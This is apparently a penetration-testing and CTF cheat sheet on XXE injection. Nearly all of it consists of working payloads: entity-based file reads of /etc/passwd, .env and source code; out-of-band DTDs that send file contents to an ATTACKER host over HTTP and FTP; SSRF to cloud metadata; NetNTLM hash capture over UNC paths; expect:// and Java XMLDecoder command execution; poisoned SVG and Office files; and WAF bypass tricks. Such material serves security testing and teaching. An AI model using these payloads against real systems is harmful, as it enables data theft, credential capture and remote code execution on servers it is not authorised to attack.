# XXE

XML External Entity injection. Use when the server parses XML you control: request bodies, SOAP, SAML, SVG uploads, DOCX/XLSX/PPTX files, RSS/sitemap feeds, XLIFF localization files, PDF/XFA, or XML config imports.

Modern libxml2 and hardened Java/.NET parsers disable external entities by default; older libraries, PHP code that sets `LIBXML_NOENT`/`LIBXML_DTDLOAD`, and misconfigured Java/.NET factories remain common. Confirm entity expansion first, then test file reads and out-of-band paths.

Entity syntax:

```text
Internal general:  <!ENTITY name "value">               used as &name; in the document
External general:  <!ENTITY name SYSTEM "URI">          used as &name; in the document
External public:   <!ENTITY name PUBLIC "pubid" "URI">  used as &name; in the document
Parameter entity:  <!ENTITY % name "URI">               used as %name; inside the DTD
```

- `SYSTEM` and `PUBLIC` are interchangeable in many parsers; `PUBLIC` adds a public identifier before the system URL.
- General entities (`&name;`) are referenced in the XML body; parameter entities (`%name;`) are referenced inside DTD/entity declarations and are central to blind/OOB XXE.
- An entity must be declared before it is referenced.

## Detect

Inject an internal entity:

```xml
<?xml version="1.0"?>
<!DOCTYPE root [ <!ENTITY test "XXE_TEST"> ]>
<root>&test;</root>
```

If `XXE_TEST` is rendered in the response, entity substitution is enabled. Next check external file resolution:

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>&xxe;</root>
```

When you only control one value in an existing XML document, place the `DOCTYPE` before the existing root element or wrap the controlled value in a valid XML document and keep the original field names.

If in-band output is empty, test an external parameter-entity callback from the DTD:

```xml
<!DOCTYPE root [ <!ENTITY % xxe SYSTEM "http://ATTACKER/probe"> %xxe; ]>
<root/>
```

A hit on your listener confirms external parameter entities resolve even when the response reflects nothing. Send the payload as `Content-Type: application/xml` (or `text/xml`, `application/soap+xml`, `image/svg+xml`, `application/x-xliff+xml` depending on the endpoint).

## Entry Points

- Request body with `Content-Type: application/xml` or `text/xml`.
- Endpoints that accept JSON or form data but may also parse XML (try changing `Content-Type` and converting fields to XML).
- SVG uploads, office document import, PDF/XFA or XLIFF processing, XML metadata (XMP) extraction, RSS/sitemap fetchers.
- SOAP (`<soap:Envelope>`) and SAML (`<samlp:Response>`) parsed before authentication.
- XML config imports, server-side document parsers (thumbnailer, indexer, print workflow), and Java `XMLDecoder.readObject()` sinks.

### Content-Type Switching

Endpoints expecting JSON often share an XML parser. Keep field names as elements and send raw XML:

```http
POST /api/search HTTP/1.1
Host: TARGET
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><search>name</search><value>&xxe;</value></root>
```

`{"search":"name","value":"test"}` roughly maps to `<root><search>name</search><value>test</value></root>`. Also try the same XML body against `application/x-www-form-urlencoded` endpoints by changing `Content-Type: text/xml`; parser errors or SAX/stack traces reveal which content types reach an XML parser.

## File Read

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<root>&xxe;</root>
```

Common targets:

```text
/etc/passwd
/etc/hostname
/etc/hosts
/proc/self/environ
/proc/self/cmdline
/proc/self/cgroup
/flag
/flag.txt
/var/www/html/index.php
/var/www/html/.env
/app/app.py
```

Windows paths use a `file://` URI:

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini"> ]>
<root>&xxe;</root>
```

```text
C:/Windows/win.ini
C:/Windows/System32/drivers/etc/hosts
C:/inetpub/wwwroot/web.config
```

PHP filters preserve source code, binary data, and newlines:

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
]>
<root>&xxe;</root>
```

Decode the returned base64. `php://filter/read=convert.base64-encode/resource=...` is equivalent; use the filter whenever raw file bytes contain newlines or characters that break XML. If `expect` is installed (rare), try `expect://id` for direct command execution.

Some Java parsers return a directory listing when the entity points at a directory:

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/"> ]>
<root>&xxe;</root>
```

On Windows hosts, point the entity at a UNC path and capture SMB authentication with Responder:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://///ATTACKER/share/x">]>
<root>&xxe;</root>
```

```bash
Responder.py -I eth0 -v
```

A captured NetNTLM hash may be crackable with hashcat. If the `file://` form fails, test a raw UNC path such as `\\ATTACKER\share\x` for parsers that accept it.

## Wrappers and Protocol Pivots

### PHP

- `php://filter/convert.base64-encode/resource=/path` reads local files and returns base64 (see [PHP wrappers](php.md#wrappers)).
- `expect://id` executes commands only when the `expect` extension is loaded and enabled:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "expect://id"> ]>
<root>&xxe;</root>
```

- `data://text/plain;base64,...` can inline DTD text or payloads when PHP's `data` wrapper is enabled by the parser configuration.
- If the file-read wrapper is filtered, try `compress.zlib://`/`php://filter` combinations and protocol case or slash variants.

### Java

Java parsers often support `jar:` URLs. Load an external DTD from a remote ZIP/JAR or read a local archive entry:

```xml
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "jar:http://ATTACKER/evil.zip!/evil.dtd">
  %dtd;
]>
<root/>
```

```xml
<!DOCTYPE root [<!ENTITY xxe SYSTEM "jar:file:///var/app/data.jar!/config.xml">]>
<root>&xxe;</root>
```

Remote `jar:` archives are downloaded and the named entry is read; this can bypass naive URL filters that look for plain `http://` and has been used for temp-file pivots when a slow HTTP response keeps the downloaded archive on disk.

## SSRF

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/admin">
]>
<root>&xxe;</root>
```

Use for internal admin panels, localhost-only APIs, and cloud metadata endpoints that need no custom headers, such as AWS IMDSv1 (`http://169.254.169.254/latest/meta-data/`). GCP/Azure metadata usually requires custom request headers, which plain XXE cannot set. See [SSRF](ssrf.md#cloud-metadata) for metadata paths and pivots.

If the response is not reflected, detect the request with an out-of-band listener. Try parser-supported URL handlers such as `ftp://` and Java `jar:` when `http://` is filtered; many parsers only implement `file`, `http`, `https`, and `ftp`.

### Schema Locations

Validating parsers can fetch XML Schema URLs from attributes without a `DOCTYPE`:

```xml
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:noNamespaceSchemaLocation="http://ATTACKER/probe.xsd">...</root>
```

```xml
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:schemaLocation="urn:test http://ATTACKER/probe.xsd">...</root>
```

This only fires when schema validation is enabled and the parser fetches remote schemas; use it for SSRF/OOB confirmation or when `DOCTYPE` is filtered, not as a guaranteed default behavior.

## OOB

Use when direct file read is not reflected or the parser only reports errors.

Host `xxe.dtd` on the attacker server:

```xml
<!ENTITY % file SYSTEM "file:///flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?x=%file;'>">
%eval;
%exfil;
```

Send the payload:

```xml
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://ATTACKER/xxe.dtd">
  %dtd;
]>
<root/>
```

The external DTD is needed because parameter-entity references cannot be nested inside markup declarations in the internal subset. The `&#x25;` is a numeric reference to `%`, used to declare the nested parameter entity `exfil`; `&#x26;`/`&#x27;` similarly encode `&`/`'` in nested declarations.

If the file contains newlines or XML-breaking characters, exfiltrate it as base64:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?x=%file;'>">
%eval;
%exfil;
```

For multi-line files or when HTTP URL-length/character limits interfere, exfiltrate over FTP; FTP logs receive the data and accept newlines more reliably:

```xml
<!ENTITY % file SYSTEM "file:///flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://ATTACKER:2121/%file;'>">
%eval;
%exfil;
```

Listen with an FTP-capable OOB server (`xxeserv`, `230-OOB`) and URL-encode or base64-encode file content when the filename would contain path separators or invalid URI characters.

### Error-Based

Use when outbound HTTP is blocked or parser errors are visible. `error.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

```xml
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://ATTACKER/error.dtd">
  %dtd;
]>
<root/>
```

The parser error includes the file contents after `/nonexistent/`. For binary or multi-line files, wrap the file read with `php://filter/convert.base64-encode/resource=/flag.txt` and include the encoded value in the nonexistent path.

#### Local DTD Reuse

When external DTDs are blocked but local DTD files exist, repurpose one of their parameter entities. The system DTD must exist on the target and declare a parameter entity you can redefine:

```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
    %eval;
    %error;
  '>
  %local_dtd;
]>
<root/>
```

Common local DTDs and injectable entities:

```text
Linux:
/usr/share/yelp/dtd/docbookx.dtd                  %ISOamso
/usr/share/xml/fontconfig/fonts.dtd               %constant
/usr/share/xml/svg/svg10.dtd, svg11.dtd
/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd

Windows:
C:\Windows\System32\wbem\xml\cim20.dtd            %SuperClass
```

Enumerate DTDs on a target image or generate payloads for known ones with [dtd-finder](https://github.com/GoSecure/dtd-finder); for Windows DTDs use the same pattern with `file:///C:/Windows/System32/wbem/xml/cim20.dtd` and redefine `%SuperClass`.

#### lxml / libxml2 Parameter-Entity Leak

Hardened XML code that disables entity resolution but still loads DTDs can leak file contents through parser errors on older lxml/libxml2 builds (fixed in lxml 5.4.0 and libxml2 2.13.8):

```xml
<!DOCTYPE colors [
  <!ENTITY % a '
    <!ENTITY % file SYSTEM "file:///flag.txt">
    <!ENTITY % b "<!ENTITY c SYSTEM 'meow://%file;'>">
  '>
  %a; %b;
]>
<colors>&c;</colors>
```

The parser fails while resolving the unknown `meow://` URI and reflects the expanded file contents in the error message. Try this against Python lxml services with `resolve_entities=False` when `load_dtd` is enabled.

## XInclude

Use when `DOCTYPE` or entity declarations are blocked but XML parsing still works:

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///flag.txt" parse="text"/>
</root>
```

If you can only inject a single element, declare the namespace on the include itself:

```xml
<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///flag.txt" parse="text"/>
```

- XInclude is processed only when the parser enables it (for example Java `setXIncludeAware(true)`, or PHP DOM/XSLT paths that call `xinclude()`), so failure does not rule out XXE.
- `parse="text"` inserts raw file text; `parse="xml"` expects well-formed XML.
- `href` also accepts `http://` URLs for SSRF or OOB callbacks.

## File Formats

### SVG

SVG upload:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="50">
  <text x="10" y="30">&xxe;</text>
</svg>
```

SVG rasterizers and preview workers can also fetch external `<image>` references; try `file:///etc/hostname` or `expect://id` when PHP `expect` is loaded:

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" version="1.1" height="200">
  <image xlink:href="file:///etc/hostname" width="200" height="200"></image>
</svg>
```

The parsed value often appears inside the rendered preview, so retrieve or view the generated image. If the SVG is served inline, it can also cause stored XSS; see [Upload SVG](upload.md#svg) and [XSS](xss.md).

### Office Open XML

DOCX/XLSX/PPTX: unzip the archive, insert the `DOCTYPE` and entity reference into the parsed XML part (`word/document.xml`, `xl/sharedStrings.xml`, `xl/workbook.xml`, `ppt/presentation.xml`, `[Content_Types].xml`, `_rels/.rels`), then rezip and upload:

```bash
mkdir docx && cd docx
unzip ../input.docx
# edit word/document.xml (or xl/sharedStrings.xml, etc.)
zip -r ../pwn.docx .
```

Prefer `zip -r`/`zip -u` over 7-Zip when repacking OOXML; some Excel/Word parsers reject archives with changed compression/headers.

XLSX example using `xl/sharedStrings.xml` and a remote DTD:

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE sst [<!ENTITY % asd SYSTEM "http://ATTACKER/xxe.dtd">%asd;%c;]>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="1" uniqueCount="1">
  <si><t>&rrr;</t></si>
</sst>
```

`xxe.dtd`:

```xml
<!ENTITY % d SYSTEM "file:///etc/passwd">
<!ENTITY % c "<!ENTITY rrr SYSTEM 'ftp://ATTACKER:2121/%d;'>">
```

Use FTP when the file has newlines; use `php://filter/convert.base64-encode/resource=...` for PHP targets. Rebuilding a document once and changing only the remote DTD lets you retry files without rezipping.

### Other Document and Feed Formats

- **ODT/ODS/ODP/ODG, EPUB, KMZ:** ZIP containers with XML parts; extract, add the `DOCTYPE`/entity to a parsed XML file, and rezip. Preserve archive layout (for ODF/EPUB keep the `mimetype` entry first and uncompressed).
- **PDF XFA and XMP metadata:** PDF forms and embedded XMP metadata in images/PDFs are XML payloads parsed by PDF libraries, indexers, and metadata readers. Inject a `DOCTYPE`/external entity into the XML part of an otherwise valid file; processing may be asynchronous, so wait for callbacks. Test image metadata too using Burp Upload Scanner or a valid template file.
- **XLIFF:** localization uploads (`Content-Type: application/x-xliff+xml`) parse XML. Prepend a `DOCTYPE` with an external parameter entity to `<xliff>`; error-based DTDs often return the file contents in JSON/HTTP error messages.
- **RSS/Atom/sitemap feeds:** feeds fetched by the server are XML parse sinks.
- **SOAP/SAML:** prepend the `DOCTYPE` before the root element. If the document is signed, target unsigned parsing paths or endpoints that parse before signature verification. In permissive XML signature verifiers, also test remote `Reference URI`/`RetrievalMethod` dereferences with an OOB callback.
- **ZIP/archive handling:** see [Upload](upload.md#archive-upload) for traversal and archive extraction issues that pair with XML uploads.

Example RSS payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE rss [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<rss version="2.0">
  <channel>
    <title>&xxe;</title>
    <link>http://example.com/</link>
    <description>feed</description>
  </channel>
</rss>
```

## Java XMLDecoder

Applications that pass attacker-controlled XML to `XMLDecoder.readObject()` allow arbitrary object construction, which can be RCE without an external entity:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<java version="1.8.0" class="java.beans.XMLDecoder">
  <object class="java.lang.ProcessBuilder">
    <array class="java.lang.String" length="3">
      <void index="0"><string>/bin/sh</string></void>
      <void index="1"><string>-c</string></void>
      <void index="2"><string>id</string></void>
    </array>
    <void method="start"/>
  </object>
</java>
```

On Windows use `cmd`, `/c`, and your command. This is an XML deserialization sink rather than classic XXE; see [Deserialization](deserialization.md#java-deserialization).

## Bypasses

### Parser Checks

- **PHP:** entity substitution requires libxml flags such as `LIBXML_NOENT`, and external DTD loading may require `LIBXML_DTDLOAD`. Older code using `libxml_disable_entity_loader()` blocks loading; `LIBXML_NONET` blocks network fetches but local files/XInclude may still work.
- **Java:** `DocumentBuilderFactory`/SAX parsers are vulnerable by default unless hardened. Check for `disallow-doctype-decl`, disabled `external-general-entities`/`external-parameter-entities`, secure processing, or a custom `EntityResolver`. XInclude usually needs `setXIncludeAware(true)`.
- **.NET:** modern defaults disable DTD processing/entity resolution; older `XmlDocument`/`XmlReader` configurations with `DtdProcessing.Parse` and a non-null `XmlResolver` are vulnerable.
- **Python:** stdlib `xml.etree.ElementTree` does not resolve external entities; `lxml` depends on its parser options (`resolve_entities`, `load_dtd`) and older lxml/libxml2 builds can still leak via parameter entities (see Error-Based).
- **WAF blocks `DOCTYPE`, `ENTITY`, or `SYSTEM`:** try encodings, parameter entities, XInclude, or an uploaded document (SVG/OOXML/XLIFF/XMP).
- **Only internal entities expand:** look for a second sink (error messages, SSRF, template rendering, parser side effects).

### Encoding Bypasses

UTF-16 payloads still parse as XML while bypassing ASCII keyword filters; UTF-7 works only on legacy/parser-dependent builds:

```bash
iconv -f UTF-8 -t UTF-16BE payload.xml > payload-utf16be.xml
iconv -f UTF-8 -t UTF-16 payload.xml > payload-utf16.xml
iconv -f UTF-8 -t UTF-7 payload.xml > payload-utf7.xml
```

Add a BOM or adjust the XML declaration's `encoding` if the parser requires it, and send the raw bytes with `Content-Type: application/xml; charset=UTF-16` or no charset. Mixed/two-encoding documents (ASCII declaration plus UTF-16 body) can desynchronize WAF and parser; behavior differs between Xerces2 and libxml2.

### Filter and Syntax Bypasses

- Use `PUBLIC "id" "URL"` instead of `SYSTEM "URL"` when a WAF blocks the `SYSTEM` token; parsers still fetch the system URL.
- Numeric character references in entity values delay construction of nested declarations (`&#x25;` = `%`, `&#x26;` = `&`, `&#x27;` = `'`) and evade regexes that expect literal `%` or `&`.
- Use parameter entities instead of general entities; a parameter-entity callback often works even when `&xxe;` is stripped from the body.
- Try URI variants if `file://` is filtered: bare path `SYSTEM "/etc/passwd"`, `file:/etc/passwd`, `file://localhost/etc/passwd`, case variants, `php://filter`, and Java `jar:file://...!/...`.
- Use an external DTD or XInclude when `DOCTYPE` is partially filtered; host the DTD on a separate domain/protocol path.
- If only JSON/form fields are accepted, convert the request body to XML and switch `Content-Type`; if only body values are reflected into server-built XML, use XInclude or XML injection/tag injection.
- If external connections are blocked, use [local DTD reuse](#local-dtd-reuse), error-based exfiltration, or local file reads through wrappers.

## Tools

- [enjoiz/XXEinjector](https://github.com/enjoiz/XXEinjector) - automated XXE exploitation with direct and OOB methods
- [staaldraad/xxeserv](https://github.com/staaldraad/xxeserv) - HTTP/FTP OOB server for XXE payloads
- [lc/230-OOB](https://github.com/lc/230-OOB) - out-of-band XXE server and payload generator
- [BuffaloWill/oxml_xxe](https://github.com/BuffaloWill/oxml_xxe) - embed XXE/XML payloads into DOCX/XLSX/PPTX/ODT/SVG/XML files
- [whitel1st/docem](https://github.com/whitel1st/docem) - embed XXE/XSS payloads in DOCX/ODT/PPTX files
- [GoSecure/dtd-finder](https://github.com/GoSecure/dtd-finder) - enumerate local DTDs and generate local-DTD payloads
- [luisfontes19/xxexploiter](https://github.com/luisfontes19/xxexploiter) - XXE payload generator and exploit helper

## Workflow

1. Find the XML sink and confirm internal entity expansion (`XXE_TEST`).
2. Try in-band file read (`file:///flag`, `/etc/passwd`, Windows paths, PHP filter for source, directory listing).
3. If not reflected, test SSRF and OOB callbacks with an external DTD (`http://`, `ftp://`) or parameter-entity probe.
4. If `DOCTYPE`/entities are blocked, switch to XInclude, encoding/protocol bypasses, or upload formats (SVG, OOXML, XLIFF, XMP/XFA, RSS).
5. If egress is blocked or only errors are visible, use error-based DTDs, base64 wrappers, or [local DTD reuse](#local-dtd-reuse); try the lxml parameter-entity leak when applicable.
6. If direct read fails, use error-based or base64 exfiltration and pivot through internal services or metadata.
7. Check for wrappers (`php://filter`, `expect://`, `jar:`) and non-XXE XML sinks such as Java `XMLDecoder`; validate with real file contents rather than only observing callbacks.

## References

- [PortSwigger XXE](https://portswigger.net/web-security/xxe)
- [PortSwigger Blind XXE](https://portswigger.net/web-security/xxe/blind)
- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [HackTricks XXE](https://hacktricks.wiki/en/pentesting-web/xxe-xee-xml-external-entity.html)
- [PayloadsAllTheThings XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
- [GoSecure: dtd-finder](https://github.com/GoSecure/dtd-finder)
- [GoSecure XXE Workshop](https://gosecure.github.io/xxe-workshop/)
- [PHP Manual: libxml constants](https://www.php.net/manual/en/libxml.constants.php)
